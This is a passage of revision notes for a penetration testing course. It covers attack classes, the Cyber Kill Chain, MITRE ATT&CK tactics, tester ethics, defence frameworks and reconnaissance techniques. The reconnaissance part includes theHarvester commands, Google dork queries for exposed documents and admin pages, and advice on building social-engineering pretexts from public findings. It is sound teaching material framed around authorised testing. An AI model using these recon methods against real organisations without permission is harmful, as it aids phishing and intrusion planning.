- CSA: **agentic AI** could compress attacks from **days into hours**.
- **UK NCSC (May 2025): fully automated, end-to-end advanced attacks unlikely before 2027.**

### 3.3 ⭐ Where attackers get in

| Route | Share | Detail |
|---|---|---|
| **Exploited vulnerabilities** | **31%** of breaches (**42%** in APAC) | **Overtook stolen credentials for the first time.** Mandiant: 32%. Most common on **internet-facing systems** — VPNs, firewalls |
| **Third parties / suppliers** | **48%** of breaches involved a third party | Only **23%** of third-party organisations fully fixed **missing or weak MFA** on cloud accounts |
| **Credential abuse** | **13%** (**25%** APAC) | Stolen passwords, session cookies, tokens |
| **Phishing** | ~**60%** of intrusion routes (ENISA) | **Voice phishing** was the **second** most common way in (Mandiant) |
| Misconfiguration / cloud | — | Weak spots: unpatched internet-facing systems, web apps, cloud misconfig, stolen credentials, people, suppliers |

**OWASP Top 10:2025 ranks Broken Access Control first (A01).**

### 3.4 ⭐⭐ FIVE CLASSES OF ATTACK — very high-yield

| Class | Attacker's position | Main impact | Example | Simulated by |
|---|---|---|---|---|
| **Passive** | Listening; **changes nothing** | **Confidentiality** | Sniffing unencrypted traffic, eavesdropping | Passive recon |
| **Active** | Remote or local; **changes data or disrupts** | **Integrity, availability** (and often confidentiality) | SQL injection that alters records; exploiting an unpatched VPN; DoS | Most pentests |
| **Close-in** | **Physically near** the target or its people | People, physical | **Shoulder surfing**, **dumpster diving**, **tailgating** | Red team (agreed) |
| **Insider** | **Trusted user** with legitimate access | Any | Stealing data, planting a keylogger/backdoor | Internal / grey-box test |
| **Distribution** | In the **supply chain** | Any, **at scale** | Poisoned update, malicious open-source package, compromised browser extension | Supplier assessment |

**Passive attack**
- Only **watches**; changes nothing.
- Threatens **confidentiality**.
- **Hard to spot** — nothing is modified and nothing unusual appears in the logs.
- **Defence: encryption** makes captured traffic unreadable.
- Testing: passive recon is **low-risk for the client**, but **still needs permission**.

**Active attack**
- **Changes data or disrupts a system.**
- Hits **integrity** (can the data be trusted), **availability** (does the system work) and often **confidentiality**.
- **Leaves traces** → more detectable.
- *Ask: did anything change?* Reading traffic changes nothing → passive.
- RoE must allow it; **DoS on production is normally excluded**.

> **Quick check:** laptop stolen from a car, thief uses saved VPN password → **Insider-class**? No — the *thief* is not a trusted user. In the CEH classification this is an **active** attack using stolen credentials from **outside**; if the *employee* had used their own access it would be **insider**. Read the question for **who holds the legitimate access**.

**Insider attack**
- Someone with **legitimate access misuses it**.
- **Accidental insider / shadow AI:** in the 2026 DBIR, **45%** of employees regularly use AI on corporate devices and **67%** access it with **non-corporate accounts**; **source code** is the data most often submitted.
- Figures are regional: internal actors **1%** of APAC breaches but **20%** in EMEA — so regional stats depend on who contributed data.

**Distribution attack**
- Tampering with **hardware or software before it reaches the victim**.
- A compromised update or open-source package reaches **every customer who installs it**.
- ENISA: compromised open-source repositories, malicious browser extensions, breached service providers.
- Why attackers like it: **one supplier compromise reaches many victims, who install the malware themselves as a normal update.**
- OWASP Top 10:2025 lists **Software Supply Chain Failures (A03)**.
- Testing a supplier's systems needs **the supplier's permission**.

### 3.5 ⭐⭐ CYBER KILL CHAIN (Lockheed Martin, 7 steps)

| # | Step | What happens | Example | Defender breaks it by |
|---|---|---|---|---|
| **1** | **Reconnaissance** | Research the target, harvest emails | Harvesting staff emails from a web conference | **Limiting what is public** about staff + training them |
| **2** | **Weaponisation** | Couple exploit + backdoor into a payload | Exploit + backdoor hidden in a fake invoice | **Nothing directly** — it happens on the **attacker's side** |
| **3** | **Delivery** | Send the payload to the victim | Email, a website, a USB stick | **Email filtering, web filtering** |
| **4** | **Exploitation** | Vulnerability triggered, attacker's code runs | Opening the invoice triggers a flaw | **Patching**; macros from the internet **blocked by default since 2022** |
| **5** | **Installation** | Malware installed to keep a foothold | Small program set to start at every boot | **Application allowlisting**; **EDR** |
| **6** | **Command & Control (C2)** | Malware calls home → remote control channel | A beacon to the attacker's server over HTTPS | **Blocking and monitoring outbound connections** |
| **7** | **Actions on Objectives** | Achieve the original goals | Stealing data, encrypting servers | **Segmentation**, monitoring, **tested backups** |

**The attacker has to complete every link — breaking ANY one link stops the attack.**

> **Quick checks:**
> - Employee opens a fake invoice but **nothing happens because the software was patched** → link **4 Exploitation** broke.
> - **Email filter caught it first** → link **3 Delivery** broke.
> - Phishing email in each model: **Kill Chain = Delivery (3)** · **CEH lifecycle = Reconnaissance** · **ATT&CK = Initial Access (T1566)**.

### 3.6 ⭐⭐ MITRE ATT&CK — the 15 tactics (v19.2)

ATT&CK = a **free knowledge base built from observed real-world attacks**.
- **Columns = tactics** → the attacker's **goal** at that point (**the "why"**), roughly in order.
- **Cells = techniques** → **specific ways** to reach the goal (**the "how"**).
- The **number under a column** counts its techniques (Discovery 34, Stealth 30 in v19) — **counts change with each release**.
- A **number in brackets** (e.g. Active Scanning **T1595**) counts **sub-techniques**.

| # | Tactic | The attacker is trying to… |
|---|---|---|
| 1 | **Reconnaissance** | Gather information to plan the attack |
| 2 | **Resource Development** | Get the infrastructure, accounts, tools or access the attack will need |
| 3 | **Initial Access** | Get into the network |
| 4 | **Execution** | Run their own code |
| 5 | **Persistence** | Keep their foothold, even through reboots and password changes |
| 6 | **Privilege Escalation** | Gain higher permissions (user → administrator) |
| 7 | **Stealth** | Hide and look like normal activity |
| 8 | **Defense Impairment** | Disable or weaken security controls (e.g. switch off antivirus) |
| 9 | **Credential Access** | **Steal account names and passwords** |
| 10 | **Discovery** | Learn the environment from inside (which machines exist, where the data is) |
| 11 | **Lateral Movement** | Move from one machine to another |
| 12 | **Collection** | Gather the data they want |
| 13 | **Command and Control** | Communicate with compromised machines |
| 14 | **Exfiltration** | Move stolen data out of the network |
| 15 | **Impact** | Disrupt, destroy or encrypt systems and data — **where ransomware lives** |

> ⚠️ **Version 19 (April 2026) SPLIT "Defense Evasion" into "Stealth" and "Defense Impairment".** **Material listing 14 tactics is older.** If an MCQ offers "Defense Evasion" as a current tactic, it's the pre-v19 answer.

### 3.7 Inside a technique — T1621 MFA fatigue
| Section | Content |
|---|---|
| **ID, tactic, platforms** | **T1621** sits in **Credential Access (TA0006)** |
| **Description (how it works)** | The attacker **already has the password**, so they keep **triggering MFA prompts** until the user taps **approve** to make it stop |
| **Procedure examples (who used it)** | **APT29**, **Scattered Spider**, **LAPSUS$** |
| **Mitigations** | **M1036** Account Use Policies, **M1032** Multi-factor Authentication |
| **Detection strategy** | Links to detection analytics |

**Why it matters:** testers use it to make tests realistic and reports consistent; defenders use the same page to prevent and detect.

### 3.8 CEH five phases of hacking (the attacker lifecycle)

```
1. Reconnaissance → 2. Scanning → 3. Gaining Access → 4. Maintaining Access → 5. Covering Tracks
   Learns about       Finds live      Breaks in            Stays in and spreads      Hides the evidence
   the target         hosts, ports,   Runs code,           (persistence, lateral)    Logs, files, tools
                      weaknesses      steals creds,
                      → escalates
                     ⟲ Each new foothold starts the cycle again
```

| Phase | What the attacker does | 2026 examples | In depth |
|---|---|---|---|
| **Reconnaissance** | Gathers information. **Passive**: no contact (web search, social media, public records). **Active**: interacts with it | Researching staff/roles for **phone pretexts**, finding subdomains, **searching for leaked credentials**, **buying ready-made access from a broker** (ATT&CK: Resource Development) | L04–L05 |
| **Scanning** | Probes for live hosts, running services, vulnerabilities | **Internet-wide scans** for exposed VPNs and firewalls; inside the network the same idea is ATT&CK's **Discovery** | L06, L08 |
| **Gaining Access** | Breaks in, runs code, steals credentials, escalates | **Exploits against edge devices** (most common way in); help-desk **voice phishing to reset MFA**; stolen **long-lived tokens and session cookies** (no password needed) | L09, L12 |
| **Maintaining Access** | Survives reboots, spreads, keeps remote control | **Extra admin accounts** or a stolen token that look normal; **lateral movement**; **C2 frameworks** | L13 |
| **Covering Tracks** | Hides the evidence | **Hide**: delete/edit logs (ATT&CK v19: **Stealth**). **Disable**: switch off EDR/IDS/firewalls (**Defense Impairment**). **Blend in**: use the system's own admin tools (**"living off the land"**). **Retention**: **logs shipped off the machine as they are written cannot be wiped** — and deleting logs is itself an alarm, because normal users do not do it | L14 |

Mandiant: keeping logs for only **90 days** leaves organisations blind to long intrusions.

### 3.9 ⭐ Three views of one attack (mapping table)

| Lifecycle phase | Cyber Kill Chain | MITRE ATT&CK tactics |
|---|---|---|
| **Reconnaissance** | 1 Recon · 2 Weaponise (part of 1) | Reconnaissance · Resource Development |
| **Scanning** | (part of 1 Recon) | Reconnaissance (Active Scanning) · Discovery |
| **Gaining Access** | 3 Delivery · 4 Exploitation | Initial Access · Execution · Credential Access · Privilege Escalation |
| **Maintaining Access** | 5 Installation · 6 C2 | Persistence · Lateral Movement · Command and Control · Collection · Exfiltration · Impact |
| **Covering Tracks** | 7 Actions on Objectives | Stealth · Defense Impairment |

**One attack at three levels of detail:** the **Kill Chain tells the story**, the **lifecycle organises this module**, **ATT&CK gives the detail**. *The edges do not line up exactly.*

### 3.10 How fast attackers move (memorise the numbers)

| Metric | Value |
|---|---|
| Median time between first access and **hand-off to a second criminal group** | **22 seconds** (over 8 hours in 2022) |
| Average **breakout time** — first foothold → other machines | **29 minutes** (fastest 2025: **27 seconds**) |
| Median **dwell time** before discovery | **14 days** (**122 days** in espionage cases) |
| Intrusions **found by the organisation itself** | **52%** (up from 43%) |

The phases **overlap and repeat, often automatically** → defenders need **detection as well as prevention**.

### 3.11 Case study: UNC3886 (Singapore, high-yield local example)

| Lens | Detail |
|---|---|
| **When/who named** | Named publicly by the **Coordinating Minister for National Security on 18 July 2025**; **CSA and IMDA disclosed the campaign on 9 February 2026** |
| **Campaign** | A *"deliberate, targeted, and well-planned campaign"* against Singapore's **telecommunications sector** |
| **Target** | **All four major Singapore telcos** |
| **Way in** | A **zero-day exploit** (a flaw with **no patch yet**) to **bypass a perimeter firewall** |
| **Stay & hide** | **Rootkits** to *"maintain persistent access and cover their tracks and evade detection"* |
| **Detected by** | **The telcos themselves**, who alerted IMDA and CSA |
| **Impact** | Limited access to critical systems, a **small amount of technical data** taken; **no service disruption**, **no evidence customer records were accessed** |
| **Response** | **Operation CYBER GUARDIAN** — the largest multi-agency cyber operation Singapore has mounted: **100+ defenders over 11+ months** |

**Through the frameworks:**
- **Motive/actor:** **Espionage** by a **state-linked APT**, top of the skill range.
- **Attack class:** **Active**, from **outside**.
- **Lifecycle:** Gaining Access (firewall exploit) → Maintaining Access (rootkits) → Covering Tracks (rootkits also hid the intrusion).
- **Kill Chain:** 4 Exploitation → 5 Installation → 7 Actions on Objectives.
- **ATT&CK:** Initial Access (exploiting an internet-facing system) · Persistence + Stealth (rootkits) · Exfiltration.

### 3.12 Designing the test — four questions
| Ask | Decide |
|---|---|
| **Who** would attack us, and why? | Which attacker to **simulate** |
| **Where** do they start? | **External or internal** test (NIST: external usually done first) |
| **What do they know**? | **Black, grey or white box** (L01) |
| **How far may we go?** | **Overt** pentest vs **covert** red team; limits in the **RoE** (L03) |

### 3.13 ⭐ Pentest vs Red Team

| | **Pentest** | **Red team (Adversarial Attack Simulation Exercise)** |
|---|---|---|
| **Aim** | *"Identify as many vulnerabilities as possible, **in a limited scope**"* | *"Stress and enhance"* the organisation's **ability to detect and respond** |
| **Who knows** | **Overt** — the defenders know | **Covert** — NIST describes upper management permitting it **without IT staff knowing** |
| **Method** | Normally **no social engineering or physical testing** | **Objective-based**, may use **social engineering** and physical intrusion |

**ABS: red teaming BUILDS ON pentesting and does NOT replace it.**

### 3.14 ⭐ Attacker vs authorised tester — behaviour per phase

| Phase | Attacker | Authorised tester |
|---|---|---|
| **Recon** | Researches **anything and anyone** | Sticks to **in-scope** targets; social engineering **only if agreed** |
| **Scanning** | Scans **everything reachable** | Scans only **agreed targets, at agreed times** |
| **Gaining access** | Steals and damages | **Proves the flaw with a proof of concept**, touches the **minimum data**, reports **critical findings at once (within 24 hours)** |
| **Maintaining access** | Plants hidden backdoors and rogue accounts | Demonstrates persistence **only if agreed**, **records every account and tool**, and **removes them all at the end**; production tests run **under the client's monitoring** |
| **Covering tracks** | Deletes logs, disables defences | **Cleans up its own artefacts**, **never destroys the client's logs**, keeps evidence secure; tests evasion **only in an agreed red-team exercise** with written agreement and a client contact who can **pause or stop** it |

**Testers must document every change and remove the accounts and tools they create, so they cannot be used against the organisation.**

> **True or false: "At the end of a pentest you should clear the server logs so the client's system is left tidy." → FALSE.** Testers remove **their own** artefacts and **never** destroy client logs.

### 3.15 Leftovers become doors (CISA, 2024 — AA24-326A)
- A CISA red team got in through a **web shell** — a small backdoor script on a web server.
- Where it came from: **an earlier third-party assessment had left it behind**.
- **Lesson for testers:** you **cannot remove what you did not track** → track every artefact, remove it, **disclose any leftover**.
- **Lesson for clients:** don't rely too heavily on **endpoint** detection on each machine without **network-level** protection; **verify the clean-up**.

### 3.16 Professional conduct — codes of ethics

| Principle | In the codes' own words |
|---|---|
| **Lawful & authorised** | *"Ensure all penetration testing activities are authorized and within legal limits."* (EC-Council) |
| **Stay in scope** | *"Not exceed the scope that is detailed in the contract"*; challenge illegal/unethical requests **in writing** (CREST) |
| **Confidential** | *"Respect the confidentiality of information"* (AiSP, Singapore) |
| **Competent** | *"Provide diligent and competent service to principals."* (ISC2) |
| **Honest** | *"Inform appropriate parties of the results"* (ISACA); *"full disclosure of risk"* (EC-Council) |
| **No conflicts** | Disclose conflicts of interest (EC-Council) |
| **Responsible disclosure** | *"Should practice Responsible Disclosure"* — report serious vulnerabilities **securely to the owner or vendor, without demanding credit** (CREST) |

**Report to your client FIRST**; wider disclosure goes through a **coordinated route** the client agrees to or the law requires.

**Ethics as licence conditions (CSA):**

| CSA licence condition | Matching principle |
|---|---|
| No false representations | **Honest** |
| Compliance with CMA and PDPA | **Lawful and authorised** |
| Due care and skill, honesty and integrity | **Competent and honest** |
| Avoiding conflicts of interest | **No conflicts** |
| Using customer information only to provide the service, unless agreed in writing | **Confidential** |

**A breach of ethics can put the firm's LICENCE at risk.**

### 3.17 Best practice while testing
- **Log every action** — what you did, when, and from **which machine**.
- **Right tool, read right** — select *"the most appropriate tool"* and *"interpret and understand the output"*.
- **Keep evidence secure** — logs, screenshots, outputs are sensitive.
- **Communicate** — use only the **agreed contacts**.
- **Stop and escalate** — halt on a **critical finding** or **signs that a real attacker is already inside** ⭐
- **Check coverage** — compare against your methodology so nothing in scope is missed.
- **Plan from recon**, **be able to say why** you chose each attack path (testing is a loop).
- **Clean up** — remove artefacts and **disclose every change**.

> **Scenario:** testing a web server, you find `pwned.txt` and a script you did **not** upload → this is a **signs-an-attacker-is-already-inside** situation → **STOP, do not touch it, preserve evidence, escalate immediately** to the agreed client contact. Do **not** delete it (you'd destroy evidence) and do not keep exploiting.

### 3.18 Defence part 1 — think in layers
- **Asymmetry:** the attacker needs **only ONE way in**; the defender has to cover **all** of them.
- **Defence in depth:** layers of **people, process and technology**, so when one layer fails the next catches the attack. *Example: a phishing email meets an email filter → trained staff → MFA → EDR → central logging, in turn.* (CISA titled a 2024 red-team advisory *"the necessity of defense-in-depth"*.)
- **Zero trust:** NIST defines it as granting **no implicit trust** to users or devices **because of their network location or ownership** → being inside the office network does **not** make you trusted. (NIST SP 800-207.)
- **Frameworks beat a shopping list of tools.**

### 3.19 ⭐ NIST Cybersecurity Framework 2.0 — 6 functions

| Function | Question it answers | Example |
|---|---|---|
| **GOVERN** (the **centre**) | Who decides, and what is the policy? | Risk strategy, supplier risk |
| **IDENTIFY** | What do we have, and what is at risk? | Asset inventory, vulnerability lists |
| **PROTECT** | How do we prevent harm? | MFA, patching, training, secure configuration |
| **DETECT** | How do we spot an attack? | Monitoring, central logging |
| **RESPOND** | What do we do when an incident happens? | Incident response plan |
| **RECOVER** | How do we get back to normal? | **Tested backups** |

**GOVERN sits in the centre** *"because it informs how an organization will implement the other five Functions."*

> **Quick check:** file server encrypted by ransomware, restored from last night's **offline backup** → **RECOVER**.

### 3.20 Singapore Cyber Essentials (CSA baseline for organisations, esp. smaller ones)

| Element | Covers | CSF function |
|---|---|---|
| **Measure** | Assets: people, hardware, software, data | **Identify** |
| **Secure / Protect** | Malware protection, access control, secure configuration | **Protect** |
| **Update** | Patch software and devices | **Protect** |
| **Backup** | Back up essential data, **store offline** | **Recover** |
| **Respond** | Be ready to respond to incidents | **Respond** |

**April 2025:** CSA expanded Cyber Essentials and the larger **Cyber Trust** mark to cover **cloud, AI and operational technology (OT)**.

### 3.21 ⭐ Defending each phase

| Phase | What stops or detects it |
|---|---|
| **Reconnaissance** | **Know and shrink your own footprint** with an **asset inventory**, and **train staff** — voice phishing starts with recon on employees |
| **Scanning** | **Close unused services**, configure the rest securely, and **scan yourself** before attackers do |
| **Gaining access** | **Patch fast** — the **Essential Eight** expects **critical vulnerabilities in internet-facing services patched within 48 HOURS**; use **phishing-resistant MFA**, which the Essential Eight requires at **maturity level 2**. **Microsoft study: MFA reduced the risk of account compromise by 99.22%** |
| **Maintaining access** | **Application allowlisting**, **EDR**, **least privilege**, **network segmentation**. **82% of CrowdStrike's detections involved NO malware** → antivirus signatures alone are not enough |
| **Covering tracks** | **Ship logs off the host in near real time** to a protected store, so deleting local logs can't erase the copy **and the deletion becomes a warning sign**; keep logs **well beyond 90 days**, because one backdoor stayed hidden for nearly **400 days** |

**MITRE D3FEND** catalogues **defences** the way ATT&CK catalogues attacks: **model, harden, detect, isolate, deceive, evict, restore**.

### 3.22 The defence loop
```
1. TEST  → 2. DETECT → 3. REMEDIATE → 4. RETEST → 5. IMPROVE
   pentest or        add/tune        client fixes   confirm the      lessons feed
   red team,         detections      by risk        attack is now    the next round
   findings mapped   for the real                   prevented or
   to ATT&CK         attack                         detected
```
- NIST CSF 2.0 **ID.IM-02**: *"Improvements are identified from security tests and exercises."*
- **CIS Controls v8.1, Control 18 = Penetration Testing** (including remediating findings and validating security measures).

### 3.23 L02 recap line
Adversary = **motive + capability**. The way in is often an **unpatched edge system, people or a supplier**. **Five attack classes**, each with its own kind of test.
Phases: **recon → scan → gain access → persist → cover tracks**. **Kill Chain = the story, ATT&CK = the detail.**
A tester **cleans up and never hides**. **Ethics are also licence conditions.**
Defence: **layers**, **NIST CSF 2.0**, **Cyber Essentials**, **test → fix → retest**.

---

## 4. WEEK 4 — INFORMATION GATHERING 1 (L04)

### 4.1 What is information gathering?
Four things to find:

| Aim | Content |
|---|---|
| **Find the entry points** | The ways into the organisation: **physical** (a building, a door, a bin), **electronic** (a website, a mail server, a VPN), **human** (a receptionist, a help-desk agent, an employee on social media) |
| **Learn the organisation** | Its **people**, its **structure** and **the words it uses** |
| **Map the technical side** | **Domains, address ranges, servers and services** |
| **Spot the weak points** | A habit, a forgotten server, an old system that opens a loophole |

**Reconnaissance is the attacker's FIRST step** — gathering information before any attack. Every later phase (scanning → exploitation) is **planned from what you find here**.

**Watch for patterns of behaviour** — habits of people or systems that point to a loophole:
- Staff who always **reuse a naming scheme** for accounts.
- A server that is **never patched on the same day** as the others.
- The **internal words, product names and job titles** that make a caller sound like an **insider**.

### 4.2 ⭐ Three ways to gather — the split is CONTACT

| | **Passive** | **Active** | **Social engineering** |
|---|---|---|---|
| **Contact with target** | **None** — you read what is already public | **Yes** — you send packets to the target's systems | **You deceive the target's PEOPLE** |
| **Can the target see it?** | **No** | **Yes — it can be logged and detected** | **Sometimes, if someone reports it** |
| **Examples** | Websites, registries, search engines, **certificate logs** | **Ping sweeps, port scans, enumeration** | Impersonation, phishing |
| **Permission** | Lowest risk, but still needs permission in a test | **Written authorisation required** | **Explicit approval of who may be targeted** |

**The line between the three is contact.** If the target's own **systems or people** are touched, the activity **can be noticed**.

**Framework terms (same split, different words):**
| Way | Framework's own term |
|---|---|
| Passive | **NIST**: passive testing, no direct interaction · **ATT&CK**: Search Open Websites (**T1593**), Search Open Technical Databases (**T1596**) |
| Active | **NIST**: active testing, direct interaction such as sending packets · **ATT&CK**: **Active Scanning (T1595)** (as in L02 scanning) |
| Social engineering | **A category of its own** — the thing probed is **human trust** |

**PTES adds a middle ground: SEMI-PASSIVE** — traffic that looks like **normal internet use**, such as browsing the website or **a single DNS lookup**, with **no brute-force DNS and no deep probing**.

### 4.3 How much effort? PTES three levels

| Level | Name | What it is |
|---|---|---|
| **1** | **Compliance** | Mostly automated, driven by compliance requirements → suits a checkbox exercise |
| **2** | **Best practice** | Level 1 **plus some manual analysis** → suits most commercial tests |
| **3** | **State-sponsored** | **Extensive manual work**, most likely a large number of hours → models a **patient, well-funded adversary** |

> ⚠️ **There is NO study behind "hackers spend 90% of their time on reconnaissance."** Don't pick it as an answer.
> **Thorough reconnaissance decides how far an attack, or a test, gets.**

### 4.4 Footprinting = the pre-attack phase
**Map the target** — a map of the organisation's network and systems (target systems, applications or physical location).
**Look for clues** — anything that hints at network architecture, server types and application types.

Footprinting aims to answer:
- **Remote access?** (is there a VPN or remote desktop service open?)
- **Ports and services?** (what is open?)
- **Security mechanisms?** (which firewalls, IDS or filtering is used?)

> **Footprinting ≠ port scanning.** Footprinting is the **map**; port scanning is **one instrument** used to draw it.

### 4.5 Tools by phase

| Phase | Tools |
|---|---|
| **Passive** | Public records, **Wayback Machine**, **WHOIS/RDAP**, **IP registries**, search engines, **Google hacking**, **certificate transparency**, DNS lookups |
| **Active** | **ping, traceroute**, **nmap** (hosts, ports, services), **ARP discovery** on the LAN, **enumeration** of DNS, SMB, SNMP and SMTP |
| **Social engineering** | **No software**: human-based (impersonation) and computer-based (phishing) |

**Passive findings feed both of the other phases independently** — the domain found passively tells you which servers to scan; the staff names found passively are what a social engineer uses.

> **Quick check — passive or active?**
> 1. Look up the company's **domain registration** → **PASSIVE** (the lookup goes to the registry, never to the target).
> 2. Run a **ping sweep** across their range → **ACTIVE** (packets to every address, can be logged).
> 3. Read their **job ads** on a recruitment site → **PASSIVE** (the job board is a third party; the target sees nothing).

### 4.6 Passive sources

| Source | What it gives |
|---|---|
| **Website and literature** | The company's own pages and documents, plus brochures, annual reports and press releases |
| **Financial information** | Filings and business registries that list **what the company owns and who runs it** |
| **Archives** | **Wayback Machine** — a page removed last year may still be readable. It passed **1 trillion archived pages in October 2025** |
| **Job ads** | *"To hire a firewall engineer, you have to say which firewall you run"* — technology stack leaks |
| **Partner sites** | Suppliers and clients that **name the company on their own pages** |

**You never touch the target's systems → the target cannot see you.** That makes passive gathering **hard to defend against**: the defence is to **publish less and shrink your footprint** (L02).

### 4.7 ⭐ Footprinting tools table

| Tool | What it gives the footprint | How an attacker uses it |
|---|---|---|
| **WHOIS and RDAP lookups** (history) | Who registered the domain, the registrar and the name servers | **Domains and IP ranges** |
| **Search engines** | Pages, documents and **mistakes the crawlers indexed** | Staff names and roles |
| **DNS lookups** | The addresses, **mail servers and services** named in public records | System types |
| **Certificate transparency (crt.sh)** | **Subdomain names from public certificate logs** | Locations and data centres |
| **Sam Spade** | The all-in-one **Windows** tool of the 2000s that bundled WHOIS, DNS and traceroute | (historic) |

**Sam Spade** = discontinued Windows freeware written by **Steve Atkins in 1997**; its site no longer answers. Replaced by **OpenRDAP**, and OSINT aggregators **theHarvester, Recon-ng, SpiderFoot, amass, subfinder**.

**What passive gathering reveals → how it's used:**
| What you find | Example pretext / use |
|---|---|
| Staff names and roles | **Guess usernames and email addresses**; pick who to target |
| Locations and data centres | Find the **physical entry points** |
| Partners and suppliers | **Trusted connections** that may be weaker than the target (e.g. the firewall or IDS in the way) |
| System types (from a job ad) | **Know which defences to expect** |
| Domains and IP ranges | **Set the scope for the active phase** |

> **The pretext:** a caller to customer service drops the **names of senior executives from the annual report** and **technical details from a job ad**, and sounds like an insider. That is a **pretext built from passive findings** (L05, Part 5).

### 4.8 Public records

| Source | What it gives you |
|---|---|
| **Wayback Machine** | **Past versions of a site** — old staff pages, old technology, documents since removed |
| **ACRA Bizfile** (Singapore) | Company registration records: **officers, addresses, filings**. New portal since **9 Dec 2024** |
| **SEC EDGAR full-text search** (US-listed companies) | **Every filing since 2001** that mentions a company or a product |
| **Google Alerts / page-change monitors** | A **notice when something new is published** |

> In **December 2024**, Bizfile's **People Search** was found to show **full NRIC numbers**; the government reviewed the disclosure. **Public registries can expose more than intended, and personal data still falls under the PDPA.**

### 4.9 Email harvesting — theHarvester
| Question | Answer |
|---|---|
| **What it collects** | **Employee names, email addresses, subdomain names, host names and IP addresses** for one domain |
| **Where it looks** | **Search engines, certificate transparency logs, passive DNS datasets and code hosts** — **many need an API key** |
| **Why address patterns matter** | One found address such as `first.last@company` **shows the pattern**, which turns a **staff list into a list of likely valid addresses** |
| **Defences** | Publish **role mailboxes** instead of personal addresses, **limit staff lists online**, **filter and monitor** mail for the addresses that leak |

**theHarvester is an OSINT tool packaged in Kali.** In **passive mode the third-party provider receives the query and the target is never contacted**. Its **active modules** (DNS brute force, contacting the target's web endpoints) **only run when selected and need written authorisation**.

```bash
theHarvester -d example.com -b all
theHarvester -d example.com -b bing,duckduckgo,crtsh -l 500
```

### 4.10 ⭐ Web search and Google hacking

**What search engines leak:**
| Category | Example |
|---|---|
| **Partners and joint ventures** | *"We just launched a joint venture with…"* |
| **Contacts and addresses** | *"For more information, please call…"* gives names, numbers and offices |
| **Announcements** | Business relationships |
| **Technology in use** | *"We use a Microsoft IIS web server with an Oracle back end"* |
| **Hidden comments** | Notes left in a page's **source** — never show on screen but **anyone can read them** |

Search engines also crawl **what should never have been public**: **directory listings, exposed documents, login pages, error messages**. **Google hacking** uses search operators to find those mistakes.
- **Johnny Long** popularised it from **2000** and coined **"Google dork"**.
- His **Google Hacking Database (GHDB)** moved to **OffSec in November 2010** and lives at **Exploit-DB**.

### 4.11 ⭐ Google search operators

| Status | Operators | Effect |
|---|---|---|
| **Documented by Google** | `"exact phrase"`, `site:`, `-word`, `filetype:`, `before:`, `after:` | Filter results |
| **Undocumented but widely used** | `intitle:`, `inurl:`, `intext:` | Match in title / URL / body text |
| **Retired** | `link:` (2017) — listed every page linking to a target · `cache:` (**September 2024**) — Google's stored copy | **Lose their purpose but not the idea** — use the **Wayback Machine** for old copies |

**Worked examples:**
- `site:example.com filetype:pdf confidential` → PDFs **on the target's domain** that mention "confidential".
- `-site:www.example.com site:example.com` → lists **other subdomains** by excluding the `www` host.
- `intitle:"index of" site:example.com` → **open directory listings**.
- `inurl:admin site:example.com` → admin pages.

**GHDB is a shortcut** — but using a dork is **passive**; *exploiting* what you find is **active**.

### 4.12 ⭐ Domains and DNS — the registration chain

```
1. REGISTRATION → 2. DELEGATION → 3. RECORDS → 4. FOOTPRINT
   A registrar records     The registry lists     Those servers publish   Addresses lead to the
   who holds the name      the authoritative       the zone: hosts, mail   IP registry, and names
                           name servers            servers, aliases, TXT   appear in certificate logs
```

**A domain name is only a label until two systems back it.**

| Actor | Role |
|---|---|
| **ICANN** | **Sets the policy** that registries and registrars follow |
| **Registry** | **Runs one top-level domain** and keeps **its database of registrations** |
| **Registrar** | **Sells names to customers** and **passes each registration to the registry** |
| **Registrant** | **The one organisation that holds each domain name** |

| Kind | How it's run |
|---|---|
| **gTLD** (.com, .org) | A generic top-level domain, under **ICANN's registration data policy** |
| **ccTLD** (.sg) | A country-code domain run by **its own manager — SGNIC for .sg**, under its own policy |

**InterNIC** is **no longer a central database** — its old WHOIS addresses **redirect to ICANN Lookup (lookup.icann.org)**.

**Each domain name has a single holder**, so a lookup leads to **one organisation**; **the registry and the registrar both hold its record**.

### 4.13 ⭐ WHOIS vs RDAP

**RDAP (Registration Data Access Protocol) is the definitive source for gTLDs (.com, .org) — since 28 January 2025, via ICANN.** For **.sg**, run **SGNIC** under its own policy.

| What you STILL get | What is HIDDEN |
|---|---|
| **Registrar**, created/expiry dates, status, **name servers**, **DNSSEC**, registrant **country** | **Registrant name, street, phones and addresses** — hidden by the **Registration Data Policy (21 August 2025)** |
| For **.sg** (SGNIC policy): registrant, admin and tech contact **names**, tech **email**, name servers, DNSSEC | — |

**Worked example — `nyp.edu.sg`:**
- Registered through **GovTech as registrar**;
- Uses **Akamai** name servers;
- **DNSSEC-signed**.
→ **The name servers tell you who hosts NYP's DNS.** **The name servers and the registrar are the most useful fields for the next step.**

> Older material and tools say **WHOIS**; the modern replacement is **RDAP**. Both answer the same question.

### 4.14 DNS hierarchy and authority

```
ROOT servers → TLD servers → AUTHORITATIVE servers ← your RESOLVER asks for you
Know which      Know which     Hold the original
servers run     name servers   records for a domain
each TLD        each domain    (e.g. nyp.edu.sg)
(.sg)           chose
```

- DNS is a **distributed, hierarchical database** mapping **names → IP addresses**. **No single server knows every name.**
- Each domain has **at least one authoritative server**, which **publishes the information about that domain and the name servers of any domain below it** — a hand-over called **delegation**.
- A **resolver** (your ISP's, or the one in your lab) **follows the delegations and caches the answers**.
- **Looking up public records through a resolver is ordinary internet use** → still **passive**.

### 4.15 Inside a DNS zone file

| Record | RFC definition | What it tells you |
|---|---|---|
| **A** | *"a host address"* (IPv4) | The hosts and their **IPv4** addresses |
| **AAAA** | *"stores a single IPv6 address"* | The hosts' **IPv6** addresses |
| **SOA** | *"marks the start of a zone of authority"* | The **primary server**, a **contact**, and the zone's **serial + timers** (refresh, retry, expire, minimum) |
| **NS** | *"an authoritative name server"* | **Who runs the domain's DNS** |
| **MX** | *"mail exchange"* | **Who handles the domain's email** |
| **CNAME** | *"the canonical name for an alias"* | An **alias**, often pointing to a **cloud or CDN provider** |
| **PTR** | *"a domain name pointer"* | The **name behind an address** → **reverse lookups** |
| **SRV** | *"several servers for a single domain"* | **Advertised services** such as SIP or LDAP |
| **TXT** | *"text strings"* | **SPF** lists every service allowed to **send** the domain's mail; **DMARC** states what to do with mail that fails; **verification tokens** name its **cloud services** |

**Anatomy of a zone:**
- **SOA serial number** must **rise with each change**; a complete copy (secondary/zone transfer) **needs a valid SOA**.
- **RFC 1918** calls `192.168.0.0/16` the **"16-bit block"** (private addresses).
- **The same file defines public services AND internal hosts, so a leaked zone leaks the internal namespace too.** ⭐

**Real examples from the lecture:**
